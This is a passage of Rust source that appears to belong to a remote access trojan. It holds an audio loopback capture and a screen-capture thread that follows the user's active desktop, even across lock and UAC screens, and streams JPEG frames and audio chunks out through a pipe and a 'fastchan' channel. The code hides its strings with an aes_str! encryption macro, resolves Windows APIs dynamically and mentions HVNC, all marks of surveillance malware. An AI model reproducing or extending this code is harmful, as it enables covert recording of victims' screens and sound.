                return Err(hr_err(aes_str!("GetDefaultAudioEndpoint"), hr));
            }
            let dev_v: &DeviceVtbl = &**(device as *mut *mut DeviceVtbl);
                    let mut audio_client: Pv = std::ptr::null_mut();
            crate::debug_eprintln!("{}", aes_str!("[media] audio: activate"));
            let hr = (dev_v.activate)(
                device,
                &IID_IAUDIO_CLIENT,
                CLSCTX_ALL,
                std::ptr::null_mut(),
                &mut audio_client,
            );
            if !ok(hr) || audio_client.is_null() {
                release_obj(device);
                release_obj(enumerator);
                return Err(hr_err(aes_str!("IMMDevice::Activate(IAudioClient)"), hr));
            }
            let ac_v: &AudioClientVtbl = &**(audio_client as *mut *mut AudioClientVtbl);
                    let mut fmt_ptr: *mut WaveFormatEx = std::ptr::null_mut();
            crate::debug_eprintln!("{}", aes_str!("[media] audio: get_mix_format"));
            let hr = (ac_v.get_mix_format)(audio_client, &mut fmt_ptr);
            if !ok(hr) || fmt_ptr.is_null() {
                release_obj(audio_client);
                release_obj(device);
                release_obj(enumerator);
                return Err(hr_err(aes_str!("IAudioClient::GetMixFormat"), hr));
            }
            let fmt = *fmt_ptr;

            // 200 ms endpoint buffer; we drain it every few ms below.
            crate::debug_eprintln!("{}", aes_str!("[media] audio: initialize"));
            let hr = (ac_v.initialize)(
                audio_client,
                AUDCLNT_SHAREMODE_SHARED,
                AUDCLNT_STREAMFLAGS_LOOPBACK,
                2_000_000, // 100-ns units
                0,
                fmt_ptr,
                std::ptr::null(),
            );
            if !ok(hr) {
                if let Some(f) = co_task_free {
                    f(fmt_ptr as Pv);
                }
                release_obj(audio_client);
                release_obj(device);
                release_obj(enumerator);
                return Err(hr_err(aes_str!("IAudioClient::Initialize(loopback)"), hr));
            }

            let mut capture: Pv = std::ptr::null_mut();
            crate::debug_eprintln!("{}", aes_str!("[media] audio: get_service"));
            let hr = (ac_v.get_service)(audio_client, &IID_IAUDIO_CAPTURE_CLIENT, &mut capture);
            if !ok(hr) || capture.is_null() {
                if let Some(f) = co_task_free {
                    f(fmt_ptr as Pv);
                }
                release_obj(audio_client);
                release_obj(device);
                release_obj(enumerator);
                return Err(hr_err(aes_str!("IAudioClient::GetService"), hr));
            }
            let cap_v: &AudioCaptureClientVtbl = &**(capture as *mut *mut AudioCaptureClientVtbl);

            let src_fmt = match fmt.w_format_tag {
                WAVE_FORMAT_PCM if fmt.w_bits_per_sample == 16 => SrcFormat::Pcm16,
                WAVE_FORMAT_IEEE_FLOAT if fmt.w_bits_per_sample == 32 => SrcFormat::Float32,
                WAVE_FORMAT_EXTENSIBLE => {
                    // WAVEFORMATEXTENSIBLE: SubFormat GUID sits at byte 24.
                    let base = fmt_ptr as *const u8;
                    let sub: Guid = std::ptr::read_unaligned(base.add(24) as *const Guid);
                    if sub == SUBTYPE_PCM && fmt.w_bits_per_sample == 16 {
                        SrcFormat::Pcm16
                    } else if sub == SUBTYPE_IEEE_FLOAT && fmt.w_bits_per_sample == 32 {
                        SrcFormat::Float32
                    } else {
                        if let Some(f) = co_task_free {
                            f(fmt_ptr as Pv);
                        }
                        release_obj(capture);
                        release_obj(audio_client);
                        release_obj(device);
                        release_obj(enumerator);
                        return Err(aes_str!("unsupported mix format (need pcm16 or float32)"));
                    }
                }
                _ => {
                    if let Some(f) = co_task_free {
                        f(fmt_ptr as Pv);
                    }
                    release_obj(capture);
                    release_obj(audio_client);
                    release_obj(device);
                    release_obj(enumerator);
                    return Err(aes_str!("unsupported mix format (need pcm16 or float32)"));
                }
            };

            let channels = fmt.n_channels.max(1) as usize;
            let rate = fmt.n_samples_per_sec.max(1) as usize;
            let block_align = fmt.n_block_align.max(1) as usize;
            // 20 ms outbound frames: rate/50 samples * channels * s16.
            let out_frame_bytes = (rate / 50).max(1) * channels * 2;

            crate::debug_eprintln!("{}", aes_str!("[media] audio: start"));
            let hr = (ac_v.start)(audio_client);
            if !ok(hr) {
                if let Some(f) = co_task_free {
                    f(fmt_ptr as Pv);
                }
                release_obj(capture);
                release_obj(audio_client);
                release_obj(device);
                release_obj(enumerator);
                return Err(hr_err(aes_str!("IAudioClient::Start"), hr));
            }

            crate::debug_eprintln!(
                "{} {}ch {}Hz {:?}",
                aes_str!("[media] audio loopback up:"),
                channels,
                rate,
                src_fmt
            );

            let mut acc: Vec<u8> = Vec::with_capacity(out_frame_bytes * 2);
            let mut sink_dead = false;
            while stop.map(|s| !s.load(Ordering::Relaxed)).unwrap_or(true) && !sink_dead {
                let mut packet: u32 = 0;
                let hr = (cap_v.get_next_packet_size)(capture, &mut packet);
                if !ok(hr) {
                    crate::debug_eprintln!(
                        "{} 0x{:08X}",
                        aes_str!("[media] audio: next_packet failed"),
                        hr as u32
                    );
                    break; // device yanked / endpoint changed
                }
                if packet == 0 {
                    sleep(5);
                    continue;
                }
                let mut data: *mut u8 = std::ptr::null_mut();
                let mut frames: u32 = 0;
                let mut flags: u32 = 0;
                let hr = (cap_v.get_buffer)(
                    capture,
                    &mut data,
                    &mut frames,
                    &mut flags,
                    std::ptr::null_mut(),
                    std::ptr::null_mut(),
                );
                if !ok(hr) {
                    crate::debug_eprintln!(
                        "{} 0x{:08X}",
                        aes_str!("[media] audio: get_buffer failed"),
                        hr as u32
                    );
                    break;
                }
                let out_samples = frames as usize * channels;
                if flags & AUDCLNT_BUFFERFLAGS_SILENT != 0 || data.is_null() {
                    acc.resize(acc.len() + out_samples * 2, 0u8);
                } else {
                    let bytes = frames as usize * block_align;
                    let src = std::slice::from_raw_parts(data, bytes);
                    match src_fmt {
                        SrcFormat::Pcm16 => acc.extend_from_slice(src),
                        SrcFormat::Float32 => {
                            acc.reserve(out_samples * 2);
                            for c in src.chunks_exact(4) {
                                let f = f32::from_le_bytes([c[0], c[1], c[2], c[3]]);
                                let s = (f.clamp(-1.0, 1.0) * 32767.0) as i16;
                                acc.extend_from_slice(&s.to_le_bytes());
                            }
                        }
                    }
                }
                let _ = (cap_v.release_buffer)(capture, frames);

                while acc.len() >= out_frame_bytes {
                    let chunk: Vec<u8> = acc.drain(..out_frame_bytes).collect();
                    let rect = [channels as i32, rate as i32, 16, 0];
                    if !sink(rect, &chunk) {
                        // Sink (parent pipe) gone: parent died or write
                        // failed; wind the loopback down cleanly.
                        sink_dead = true;
                        acc.clear();
                        break;
                    }
                }
            }

            let _ = (ac_v.stop)(audio_client);
            if let Some(f) = co_task_free {
                f(fmt_ptr as Pv);
            }
            release_obj(capture);
            release_obj(audio_client);
            release_obj(device);
            release_obj(enumerator);
            Ok(())
        })();

        co_uninit();
        result
    }
}

// ── Screen producer: JPEG video of the visible input desktop ───────────
//
// Unlike HVNC (hidden desktop), this captures what the user actually
// sees: the thread attaches to the active input desktop and BitBlt's the
// primary screen. ~2 fps, fastchan stream 1.

const SCREEN_INTERVAL: Duration = Duration::from_millis(500);
const SCREEN_JPEG_QUALITY: u8 = 55;

fn screen_thread(stop: Arc<AtomicBool>) {
    crate::debug_eprintln!("{}", aes_str!("[media] screen thread start"));
    let mut last_sent = Instant::now() - SCREEN_INTERVAL;
    while !stop.load(Ordering::Relaxed) {
        if last_sent.elapsed() < SCREEN_INTERVAL {
            std::thread::sleep(Duration::from_millis(50));
            continue;
        }
        match capture_visible_screen() {
            Ok((rect, jpeg)) => {
                last_sent = Instant::now();
                if jpeg.is_empty() {
                    continue;
                }
                let _ = fastchan::send_stream_frame(fc::STREAM_SCREEN, rect, &jpeg);
            }
            Err(e) => {
                crate::debug_eprintln!("{} {}", aes_str!("[media] screen capture failed:"), e);
                std::thread::sleep(Duration::from_secs(1));
            }
        }
    }
    crate::debug_eprintln!("{}", aes_str!("[media] screen thread exit"));
}

#[repr(C)]
struct BitmapInfoHeader {
    bi_size: u32,
    bi_width: i32,
    bi_height: i32,
    bi_planes: u16,
    bi_bit_count: u16,
    bi_compression: u32,
    bi_size_image: u32,
    bi_x_pels_per_meter: i32,
    bi_y_pels_per_meter: i32,
    bi_clr_used: u32,
    bi_clr_important: u32,
}

#[repr(C)]
struct BitmapInfo {
    bmi_header: BitmapInfoHeader,
    bmi_colors: [u32; 1],
}

const BI_RGB: u32 = 0;
const DIB_RGB_COLORS: u32 = 0;
const SRCCOPY: u32 = 0x00CC_0020;
const CAPTUREBLT: u32 = 0x4000_0000;
const SM_CXSCREEN: i32 = 0;
const SM_CYSCREEN: i32 = 1;
const DESKTOP_ALL_ACCESS: u32 = 0x000F_01FF;
const GENERIC_ALL: u32 = 0x1000_0000;
const GENERIC_READ: u32 = 0x8000_0000;

type FnOpenInputDesktop = unsafe extern "system" fn(u32, Bool, u32) -> HDesk;
type FnSetThreadDesktop = unsafe extern "system" fn(HDesk) -> Bool;
type FnCloseDesktop = unsafe extern "system" fn(HDesk) -> Bool;
type FnGetDC = unsafe extern "system" fn(HWnd) -> HDc;
type FnReleaseDC = unsafe extern "system" fn(HWnd, HDc) -> i32;
type FnGetSystemMetrics = unsafe extern "system" fn(i32) -> i32;
type FnCreateCompatibleDC = unsafe extern "system" fn(HDc) -> HDc;
type FnCreateDIBSection = unsafe extern "system" fn(
    HDc,
    *const BitmapInfo,
    u32,
    *mut *mut c_void,
    Pv,
    u32,
) -> Pv;
type FnSelectObject = unsafe extern "system" fn(HDc, Pv) -> Pv;
type FnBitBlt = unsafe extern "system" fn(HDc, i32, i32, i32, i32, HDc, i32, i32, u32) -> Bool;
type FnDeleteDC = unsafe extern "system" fn(HDc) -> Bool;
type FnDeleteObject = unsafe extern "system" fn(Pv) -> Bool;

fn capture_visible_screen() -> Result<([i32; 4], Vec<u8>), String> {
    unsafe {
        let open_input = wapi!(b"user32.dll\0", b"OpenInputDesktop", FnOpenInputDesktop)
            .ok_or_else(|| aes_str!("OpenInputDesktop not found"))?;
        let set_thread = wapi!(b"user32.dll\0", b"SetThreadDesktop", FnSetThreadDesktop)
            .ok_or_else(|| aes_str!("SetThreadDesktop not found"))?;
        let close_desk = wapi!(b"user32.dll\0", b"CloseDesktop", FnCloseDesktop)
            .ok_or_else(|| aes_str!("CloseDesktop not found"))?;
        let get_dc = wapi!(b"user32.dll\0", b"GetDC", FnGetDC)
            .ok_or_else(|| aes_str!("GetDC not found"))?;
        let release_dc = wapi!(b"user32.dll\0", b"ReleaseDC", FnReleaseDC)
            .ok_or_else(|| aes_str!("ReleaseDC not found"))?;
        let get_metrics = wapi!(b"user32.dll\0", b"GetSystemMetrics", FnGetSystemMetrics)
            .ok_or_else(|| aes_str!("GetSystemMetrics not found"))?;
        let create_dc = wapi!(b"gdi32.dll\0", b"CreateCompatibleDC", FnCreateCompatibleDC)
            .ok_or_else(|| aes_str!("CreateCompatibleDC not found"))?;
        let create_dib = wapi!(b"gdi32.dll\0", b"CreateDIBSection", FnCreateDIBSection)
            .ok_or_else(|| aes_str!("CreateDIBSection not found"))?;
        let select = wapi!(b"gdi32.dll\0", b"SelectObject", FnSelectObject)
            .ok_or_else(|| aes_str!("SelectObject not found"))?;
        let bitblt = wapi!(b"gdi32.dll\0", b"BitBlt", FnBitBlt)
            .ok_or_else(|| aes_str!("BitBlt not found"))?;
        let del_dc = wapi!(b"gdi32.dll\0", b"DeleteDC", FnDeleteDC)
            .ok_or_else(|| aes_str!("DeleteDC not found"))?;
        let del_obj = wapi!(b"gdi32.dll\0", b"DeleteObject", FnDeleteObject)
            .ok_or_else(|| aes_str!("DeleteObject not found"))?;

        // The input desktop switches (workstation lock, UAC, screensaver):
        // re-attach every capture so recording follows the user.
        let hdesk = [
            DESKTOP_ALL_ACCESS,
            GENERIC_ALL,
            GENERIC_READ,
        ]
        .iter()
        .find_map(|access| {
            let d = open_input(0, 0, *access);
            if d.is_null() {
                None
            } else {
                Some(d)
            }
        });
        let Some(hdesk) = hdesk else {
            return Err(aes_str!("no input desktop (locked session or no console)"));
        };
        if set_thread(hdesk) == 0 {
            let _ = close_desk(hdesk);
            return Err(aes_str!("SetThreadDesktop failed"));
        }

        let w = get_metrics(SM_CXSCREEN);
        let h = get_metrics(SM_CYSCREEN);
        if w <= 0 || h <= 0 {
            let _ = close_desk(hdesk);
            return Err(aes_str!("bad screen metrics"));
        }

        let desk_dc = get_dc(std::ptr::null_mut());
        if desk_dc.is_null() {
            let _ = close_desk(hdesk);
            return Err(aes_str!("GetDC(NULL) failed"));
        }

        let result = (|| -> Result<Vec<u8>, String> {
            let mem = create_dc(desk_dc);
            if mem.is_null() {
                return Err(aes_str!("CreateCompatibleDC failed"));
            }
            let mut bi: BitmapInfo = std::mem::zeroed();
            bi.bmi_header.bi_size = std::mem::size_of::<BitmapInfoHeader>() as u32;
            bi.bmi_header.bi_width = w;
            bi.bmi_header.bi_height = -h; // top-down rows
            bi.bmi_header.bi_planes = 1;
            bi.bmi_header.bi_bit_count = 32;
            bi.bmi_header.bi_compression = BI_RGB;
            let mut bits: *mut c_void = std::ptr::null_mut();
            let bmp = create_dib(mem, &bi, DIB_RGB_COLORS, &mut bits, std::ptr::null_mut(), 0);
            if bmp.is_null() || bits.is_null() {
                let _ = del_dc(mem);
                return Err(aes_str!("CreateDIBSection failed"));
            }
            let old = select(mem, bmp);
            let _ = bitblt(mem, 0, 0, w, h, desk_dc, 0, 0, SRCCOPY | CAPTUREBLT);
            let len = (w as usize) * (h as usize) * 4;
            let bgra = std::slice::from_raw_parts(bits as *const u8, len).to_vec();
            let _ = select(mem, old);
            let _ = del_obj(bmp);
            let _ = del_dc(mem);

            // BGRA -> RGB for the encoder.
            let mut rgb = Vec::with_capacity((w as usize) * (h as usize) * 3);
            for px in bgra.chunks_exact(4) {
                rgb.push(px[2]);
                rgb.push(px[1]);
                rgb.push(px[0]);
            }
            let mut out: Vec<u8> = Vec::new();
            {
                use image::ImageEncoder as _;
                let enc = image::codecs::jpeg::JpegEncoder::new_with_quality(
                    &mut out,
                    SCREEN_JPEG_QUALITY,
                );
                enc.write_image(&rgb, w as u32, h as u32, image::ColorType::Rgb8.into())
                    .map_err(|e| format!("{}: {}", aes_str!("JPEG encode failed"), e))?;
            }
            Ok(out)
        })();

        let _ = release_dc(std::ptr::null_mut(), desk_dc);
        let _ = close_desk(hdesk);
        result.map(|jpeg| ([0, 0, w, h], jpeg))
    }
}
